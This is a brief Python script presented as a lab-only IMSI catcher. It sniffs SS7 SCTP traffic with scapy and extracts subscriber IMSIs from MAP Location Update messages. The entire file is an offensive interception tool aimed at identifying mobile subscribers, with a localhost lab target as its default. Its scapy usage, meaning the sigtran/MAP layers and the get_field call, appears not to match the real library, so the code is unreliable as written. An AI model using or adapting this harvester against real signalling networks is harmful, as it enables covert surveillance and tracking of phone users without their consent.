#!/usr/bin/env python3
"""
IMSI Catcher (Lab Use Only)
"""

from scapy.all import *
from scapy.layers.sctp import *
from scapy.contrib.sigtran import *

class IMSIHarvester:
    def __init__(self, ss7_ip):
        self.ss7_ip = ss7_ip

    def harvest_imsis(self, count=10):
        """
        Harvest IMSIs from Location Update messages.
        Args:
            count (int): Number of IMSIs to capture.
        """
        print(f"[*] Sniffing {count} IMSIs from SS7 traffic...")
        sniff(
            filter=f"sctp and host {self.ss7_ip}",
            prn=self.parse_location_update,
            count=count
        )

    def parse_location_update(self, pkt):
        """Extract IMSI from MAP Location Update messages."""
        if pkt.haslayer(SCCP) and pkt.haslayer(MAP):
            imsi = pkt[MAP].get_field("imsi").value
            print(f"[+] Harvested IMSI: {imsi}")

if __name__ == "__main__":
    harvester = IMSIHarvester("127.0.0.1")  # Osmo-SS7 IP in lab
    harvester.harvest_imsis()
